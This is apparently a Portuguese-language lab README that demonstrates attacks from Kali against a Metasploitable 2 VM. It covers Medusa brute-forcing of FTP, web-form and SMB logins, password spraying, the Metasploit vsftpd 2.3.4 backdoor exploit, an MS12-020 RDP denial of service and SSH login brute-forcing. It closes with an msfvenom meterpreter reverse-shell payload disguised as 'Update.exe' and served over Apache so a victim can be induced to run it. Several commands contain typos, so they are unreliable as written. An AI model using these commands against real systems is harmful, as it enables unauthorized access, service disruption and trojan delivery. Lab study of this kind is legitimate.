# medusa-bruteforce
Demonstração de ataque de força bruta utilizando Medusa, para fins didáticos

### Informações adicionais:
Arquivos utilizados ao longo do exercício:
enum4_output.txt
pass.txt
senhas_spray.txt
smb_users.txt
users.txt

### Dados da máquina atacante:
**SO instalado:** Kali 2026.3
**ipv4:**

### Dados da máquina-alvo - 
**SO instalado:** metaspoitable 2 (sistema que contém vulnerabilidades propositalmente ativas, para fins didáticos)
**ipv4:** 192.168.248.129/24


### detalha as portas listadas em -p caso estejam abertas
`nmap -sV -p 21,22,80,445,139 192.168.248.129`


### cria arquivo de nomes de usuario para simular ataque de força bruta
`echo -e "user\nmsfadmin\nadmin\nroot" > users.txt`


### cria arquivo de senhas para simular ataque de força bruta
`echo -e #123456\npassword\nquerty\nmsfadmin" > pass.txt`


### Executa o ataque de força bruta ao alvo - Protocolo FTP
`medusa -h 192.168.248.129 -U users.txt -P pass.txt -M ftp -t 6`


### Executa ataque de força bruta em formulários web
**Pagina de teste disponivel no metaspoitable**
`http://192.168.248.129/dvwa/login.php`


### Executa o ataque à máquina alvo
`medusa -h 192.168.248.129 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6`


### Para exibir as opções do medusa para o serviço http:
`medusa -M http -q`

# Ataque em cadeia: Enumeração SMB e Password spraying
`enum4linux -a 192.168.248.129 | tee enum4_output.txt`

### exibe o que foi coletado
`less enum4_output.txt`

### criando word list de usuarios
`echo -e "user\nmsfadmin\nservice" > smb_users.txt`

### cria arquivo de senhas para simular ataque de password spraying (tenta poucas senhas, mas em muitos usuarios
`echo -e "password\n123456\nWelcome123\nquerty\nmsfadmin" > senhas_spray.txt`

### Executa o ataque com o medusa (retorna um relatorio)
`medusa -h 192.168.248.129 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50`

### valida o acesso a partir do resultado do medusa
`smbclient -L //192.168.248.129 -U msfadmin`



#Explorando falhas no FTP

### exibe informações sobre o serviço alvo
`search vsftp`

### exibe vulnerabilidade conhecida do serviço alvo
`info exploit/unix/ftp/vsftpd_234_backdoor`

### usa a vulnerabilidade conhecida do serviço alvo
`use exploit/unix/ftp/vsftpd_234_backdoor`

### exibe as opçoes adicionais
`show options`

### define o host remoto que será explorado
`set rhosts 192.168.248.129`

### exibe as opçoes de payloads
`show payloads`

### define o payload que será utilizado (obtido no resultado do comando anterior)
`set payload payload/cmd/unix/interact`

### executa o exploit
`exploit`


# Ataques DoS no Windows RDP
### Preparar uma VM Window Xp ou 7, habilitar o Desktop Remoto e anotar seu IP

### no Kali:
`msfconsole`

### exibe informações sobre o serviço alvo
`search rdp`

 **->auxiliary/dos/windows/rdp/ms12_020_maxchannelids**

### usa a vulnerabilidade conhecida do serviço alvo
`use auxiliary/dos/windows/rdp/ms12_020_maxchannelids`

`set rhosts 192.168.248.XXX`

`run`

# Explorando falhas no ssh
### No Kali, acessar 
`msfconsole`

`search ssh_login`

### usa a vulnerabilidade conhecida do serviço alvo
`use auxiliary/scanner/ssh/ssh_login`

### exibe as opções disponíneis
`info`

### criar os arquivos com as listas de senhas/usuarios que serão usados nas tentativas
`nano password.txt`
test
password
msfadmin

`nano user.txt`
test
user
msfadmin

### define o IP do alvo
`set rhosts 192.168.248.129`

### define o caminho para arquivo da lista de usuarios
`set USER_FILE /home/treino/user.txt`

### define o caminho para arquivo da lista de senhas
`set PASS_FILE /home/treino/password.txt`

### executar o exploit
`exploit`

**em caso de sucesso, automaticamente será aberta uma sessão com a máquina alvo**

### exibir as sessões ativas
`sessions`

### Informar o Id da sessão desejada para iniciar a interação com a mesma
`sessions 1`


# Adicionando backdoor em um executável

### no Kali
`msfvenom -p windows/meterpreter/reverse_tcp -a x86 platform windows -f exe LHOST=192.198.56.XXX LPORT=4444 - Update.exe`

**Obs: O IP deve ser o da máquina atacante**

### enviar o executável para a máquina alvo, usando alguma tecnica para induzir o usuário a executar o arquivo
### hospedar em um servidor apache no próprio Kali
`service apache2 start`

### copia o executavel para a pasta do servidor apache
`cp Update.exe /var/www/html`

### Na máquina alvo: pelo navegador, acessar o IP para simular a infecção
`http://192.198.56.XXX/Update.exe`

### no Kali, ativar o meterpreter
`mfsconsole`

### usa a vulnerabilidade conhecida do serviço alvo
`use multi/handler`

### define o payload
`set payload windows/meterpreter/reverse_tcp`

### exibe informações sobre o módulo (opcional)
`info`

### define o host que vai escutar a comunicação, que é o IP do atacante
`set LHOST 192.168.56.XXX`

### define a porta que vai escutar a comunicação (a mesma que foi definida no msfvenom ao gerar o exe)
`set LPORT 4444`

### executa o servidor de escuta
`run`

**Na máquina atacada, rodar o executável Update.exe**
**Neste ponto, o servidor de escuta abrirá uma sessão de terminal que permite listar arqquivos, executar comandos, etc. como se estivesse em um prompt na máquina atacada**
